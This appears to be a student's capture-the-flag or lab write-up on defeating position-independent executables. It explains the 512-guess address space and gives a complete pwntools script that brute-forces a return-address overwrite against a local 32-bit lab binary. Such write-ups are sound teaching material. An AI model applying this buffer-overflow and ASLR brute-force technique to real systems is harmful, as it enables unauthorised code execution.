## Description
so it seems this one has been compiled as a PIE. 

What is a PIE?
Position independent executable. So this is a compile time option, where instead of just relying on ASLR to move the libraries around, we also move around the actual code of the executable in the .text section. So if we get a return address overwrite, we can’t just jmp there. 

In this case, our target binary is a PIE. So each time, the code will be loaded into a different region of memory. But the code itself is still in one contiguous memory block. We have some hints– after running `./pie` a few times (for some reason the script didn’t work when I ran it) 
```c
0x565651ad
0x5658e1ad
0x566551ad
0x5658f1ad
0x565e11ad
0x566341ad
```

So we can see that there is really only three hex digits changing across re-runs. And 

For example, if we break up the address into bytes:  
```c
56 63 41 ad
```
Really we only need to bruteforce the lower 4 bits of the 63 byte in the full range of 0-16. Then we brute force 6 between 5 and 6 (2) values. Then we brute force the upper 4 bits of the 41 in the full range 0-16.

so we will have to take 2*16*16 = 512 attempts to cover the randomized space. Now, how to actually go about this for the target? 

so I wrote a script using chatgpt to instantiate the target and output the addresses using pwntools ELF and reading /proc/pid/maps. 
```c
0x565902f4
0x566142f4
0x566222f4
0x565c22f4
0x5657f2f4
0x566152f4
0x5664e2f4
```
we confirm the same pattern, so I suppose the same thing will work on x86 32 bit programs.
For the exploit script, the guessing logic is here: 
```python
# brute force the address
high = [0x565, 0x566]
low = 0x2f4

addresses = []
for h in high: 
    for m in range(0x00, 0x100): 
        addresses.append( (h << 20 | m << 12 | low))
```
 In practice, I kept getting errors so the script only gets a flag in 1/10 runs or so, which is pretty unreliable but a flag is a flag.
## Exploit

```
#!/usr/bin/env python3

from pwn import * 
import sys 
context.update(arch='i386', os='linux')
context.log_level = 'error'
DEBUG = '-d' in sys.argv
BIN = '/home/lab05/moving-target/target'
script = '''
init-pwndbg
b main 
c
'''


# brute force the address
high = [0x565, 0x566]
low = 0x2f4

addresses = []
for h in high: 
    for m in range(0x00, 0x100): 
        addresses.append( (h << 20 | m << 12 | low))

import random 
random.shuffle(addresses) # this doesn't really help but it can't hurt

def get_payload(addr):
    return b'A'*62 + p32(addr) + b'BBBB'

DRAIN_TIMEOUT = 0.02
RESP_TIMEOUT  = 0.10
INTER_TRY_SLEEP = 0.05
from time import sleep 
for i,a in enumerate(addresses): 
    print(f'attempt {i+1}/{len(addresses)} trying {hex(a)}')
    p = None 
    try: 
        p = process([BIN], env={})

        try: 
            _banner = p.recv(timeout=DRAIN_TIMEOUT)
        except EOFError: 
            _banner = b''

        payload = get_payload(a)
        p.sendline(payload)

        sleep(0.04)

        code = p.poll()

        if code is not None:
            # code may be negative for signals (e.g. -11). Normalize for printing.
            if code < 0:
                sig = -code
                try:
                    rest = p.recvall(timeout=RESP_TIMEOUT)
                except EOFError:
                    rest = b''
                print(f"proc pid={p.pid} terminated by signal {sig} (exit {code}); output={rest!r}")
            else:
                try:
                    rest = p.recvall(timeout=RESP_TIMEOUT)
                except EOFError:
                    rest = b''
                print(f"proc pid={p.pid} exited {code}; output={rest!r}")
            # move on to next candidate
            continue

                # Otherwise the process is still alive — try to read whatever it sends
        try:
            out = p.recv(timeout=RESP_TIMEOUT)
        except EOFError:
            out = b''
        if out:
            print("got output:", out.decode(errors='replace'))
            print("SOLVED!")
            break
    except Exception as e:
        print("spawn/IO exception:", repr(e))
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                try:
                    p.kill()
                except Exception:
                    pass

    sleep(INTER_TRY_SLEEP)

```
